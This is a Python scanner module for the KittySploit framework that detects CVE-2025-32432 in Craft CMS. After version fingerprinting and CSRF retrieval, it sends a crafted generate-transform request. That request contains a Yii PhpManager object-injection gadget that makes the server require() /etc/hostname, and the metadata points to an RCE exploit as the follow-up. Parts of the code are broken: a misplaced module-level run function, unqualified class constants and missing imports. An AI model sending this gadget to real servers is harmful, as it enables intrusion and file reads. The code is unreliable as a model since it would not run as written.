#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""CVE-2025-32432 — Craft CMS generate-transform inclusion surface."""

from __future__ import annotations

import json
import re
from typing import Any, Dict, Tuple

from kittysploit import *
from lib.protocols.http.http_client import Http_client


class Module(Scanner, Http_client):
    TRANSFORM_PATH = "/actions/assets/generate-transform"
    SESSION_INFO_PATH = "/actions/users/session-info"
    _JSON_HEADERS = {
        "Accept": "application/json",
        "X-Requested-With": "XMLHttpRequest",
        "Content-Type": "application/json",
    }
    VERSION_VULN = {3: (3, 9, 14), 4: (4, 14, 14), 5: (5, 6, 16)}
    VERSION_PATCHED = {3: (3, 9, 15), 4: (4, 14, 15), 5: (5, 6, 17)}

    __info__ = {
        "name": "Craft CMS CVE-2025-32432 Detect",
        "description": (
            "Fingerprints Craft CMS, checks vulnerable version ranges, and probes "
            "PhpManager require() via /etc/hostname."
        ),
        "author": ["KittySploit Team"],
        "severity": "critical",
        "cve": ["CVE-2025-32432"],
        "references": ["https://www.cve.org/CVERecord?id=CVE-2025-32432"],
        "tags": ["web", "scanner", "craftcms", "rce", "cve-2025-32432"],
        "agent": {
            "risk": "active",
            "effects": ["network_probe"],
            "expected_requests": 4,
            "produces": ["tech_hints", "risk_signals"],
            "chain": {
                "suggested_followups": [
                    "exploits/http/craftcms_cve_2025_32432_rce",
                ],
            },
        },
    }

    craft_base_path = OptString("/", "Craft CMS web root path", required=False)
    craft_asset_id = OptInteger(1, "Asset ID for generate-transform", required=False)

    def _craft_path(self, suffix: str) -> str:
        base = "/"
        for attr in ("craft_base_path", "base_path"):
            opt = getattr(self, attr, None)
            if opt is None:
                continue
            val = opt.value if hasattr(opt, "value") else opt
            if val is not None and str(val).strip():
                base = str(val).strip()
                break
        if not base.startswith("/"):
            base = "/" + base
        base = base.rstrip("/")
        suf = str(suffix or "")
        if not suf.startswith("/"):
            suf = "/" + suf
        return (base + suf) if base else suf

    def _asset_id(self) -> int:
        aid = getattr(self, "craft_asset_id", 1)
        if hasattr(aid, "value"):
            aid = aid.value
        try:
            return max(int(aid or 1), 1)
        except Exception:
            return 1

    def _timeout(self) -> float:
        t = getattr(self, "timeout", 15)
        if hasattr(t, "value"):
            t = t.value
        try:
            return max(float(t or 15), 5.0)
        except Exception:
            return 15.0

    @staticmethod
    def version_tuple(version: str) -> Tuple[int, int, int]:
        parts: List[int] = []
        for part in str(version or "").split("."):
            try:
                parts.append(int(part))
            except Exception:
                parts.append(0)
        while len(parts) < 3:
            parts.append(0)
        return tuple(parts[:3])

    @classmethod
    def is_vulnerable_version(cls, version: str) -> bool:
        vt = cls.version_tuple(version)
        major = vt[0]
        cap = VERSION_VULN.get(major)
        if not cap:
            return False
        return vt <= cap

    @classmethod
    def is_patched_version(cls, version: str) -> bool:
        vt = cls.version_tuple(version)
        major = vt[0]
        floor = VERSION_PATCHED.get(major)
        if not floor:
            return False
        return vt >= floor

    def craft_gadget(self, item_file: str) -> Dict[str, Any]:
        return {
            "assetId": self._asset_id(),
            "handle": {
                "width": 100,
                "height": 100,
                "format": "jpg",
                "interlace": "none",
                "mode": "crop",
                "quality": 100,
                "as xyz": {
                    "class": "craft\\behaviors\\FieldLayoutBehavior",
                    "__class": "yii\\rbac\\PhpManager",
                    "__construct()": [{"itemFile": item_file}],
                },
            },
        }

    def craft_fingerprint(self) -> Dict[str, Any]:
        if not hasattr(self, "http_request"):
            raise AttributeError("Craft_cms_32432 requires Http_client")
        resp = self.http_request(
            method="GET",
            path=self._craft_path("/"),
            allow_redirects=True,
            timeout=self._timeout(),
        )
        info: Dict[str, Any] = {
            "status": int(getattr(resp, "status_code", 0) or 0) if resp else 0,
            "server": resp.headers.get("Server", "?") if resp else "?",
            "powered": resp.headers.get("X-Powered-By", "?") if resp else "?",
            "version": None,
        }
        html = (resp.text or "") if resp else ""
        for rx in (
            r"Craft\s*CMS\s*([\d.]+)",
            r'generator["\'\s]*content\s*=["\']\s*Craft\s*CMS\s*([\d.]+)',
        ):
            match = re.search(rx, html, re.I)
            if match:
                info["version"] = match.group(1)
                break
        info["craft"] = any(
            m in html.lower()
            for m in ("craft cms", "craftsessionid", "craft-cp", "craft_csrf")
        )
        return info

    def craft_refresh_csrf(self) -> bool:
        resp = self.http_request(
            method="GET",
            path=self._craft_path(SESSION_INFO_PATH),
            headers={
                "Accept": "application/json",
                "X-Requested-With": "XMLHttpRequest",
            },
            session=True,
            timeout=self._timeout(),
        )
        self._craft_csrf = None
        self._craft_sid = None
        if not resp:
            return False
        try:
            data = resp.json()
            self._craft_csrf = data.get("csrfTokenValue")
        except Exception:
            self._craft_csrf = None
        jar = getattr(self, "session", None)
        if jar and hasattr(jar, "cookies"):
            self._craft_sid = jar.cookies.get("CraftSessionId")
        return bool(self._craft_csrf)

    def craft_trigger(
        self,
        item_file: str,
        extra_headers: Optional[Dict[str, str]] = None,
    ) -> Tuple[Any, str]:
        if not getattr(self, "_craft_csrf", None):
            self.craft_refresh_csrf()
        headers = dict(_JSON_HEADERS)
        headers["X-CSRF-Token"] = str(getattr(self, "_craft_csrf", "") or "")
        if extra_headers:
            headers.update(extra_headers)
        resp = self.http_request(
            method="POST",
            path=self._craft_path(TRANSFORM_PATH),
            data=json.dumps(self.craft_gadget(item_file)),
            headers=headers,
            session=True,
            timeout=self._timeout(),
        )
        prev = ""
        if resp:
            try:
                data = resp.json()
                prev = (
                    data.get("previous", {}).get("message", "")
                    or data.get("message", "")
                    or ""
                )
            except Exception:
                prev = ""
        return resp, str(prev)

    @staticmethod
    def _pre_json_text(body: str) -> str:
        text = body or ""
        idx = text.find('{"name":')
        if idx > 0:
            return text[:idx]
        if "{" in text:
            return text.split("{", 1)[0]
        return text

    @classmethod
    def parse_nginx_log_output(cls, body: str) -> str:
        text = cls._pre_json_text(body)
        non_log: List[str] = []
        for line in text.splitlines():
            line = line.rstrip()
            if not line.strip() or line.strip() == '"':
                continue
            if re.match(r"^\d+\.\d+\.\d+\.\d+\s", line):
                continue
            non_log.append(line)
        if not non_log:
            return ""
        out: List[str] = []
        prev = None
        for ln in non_log:
            if ln != prev:
                out.append(ln)
                prev = ln
        text_out = "\n".join(out)
        half = len(text_out) // 2
        if half > 20 and text_out[:half].strip() == text_out[half : 2 * half].strip():
            text_out = text_out[:half].rstrip()
        return text_out.strip()

    def craft_probe_include(self) -> Tuple[bool, str]:
        if not self.craft_refresh_csrf():
            return False, "CSRF token unavailable"
        _, prev = self.craft_trigger("/etc/hostname")
        if "foreach" in prev:
            return True, "PhpManager require() primitive confirmed (/etc/hostname)"
        if "Behavior" in prev:
            return False, "gadget rejected — likely patched (>= 5.6.17 / 4.14.15 / 3.9.15)"
        return False, f"probe inconclusive: {prev[:160]}"


def run(self):
        fp = self.craft_fingerprint()
        if not fp.get("craft") and not fp.get("version"):
            return False

        version = fp.get("version") or ""
        if version and self.is_patched_version(version):
            return False

        if not self.craft_refresh_csrf():
            self.set_info(
                severity="medium",
                cve="CVE-2025-32432",
                reason=f"Craft CMS seen (v={version or '?'}) but no CSRF/session-info",
                confidence="low",
            )
            return True

        ok, detail = self.craft_probe_include()
        if ok:
            self.set_info(
                severity="critical",
                cve="CVE-2025-32432",
                reason=detail,
                version=version or None,
                confidence="high",
            )
            return True

        if version and self.is_vulnerable_version(version):
            self.set_info(
                severity="high",
                cve="CVE-2025-32432",
                reason=f"vulnerable version {version}; probe: {detail[:120]}",
                confidence="medium",
            )
            return True
        return False
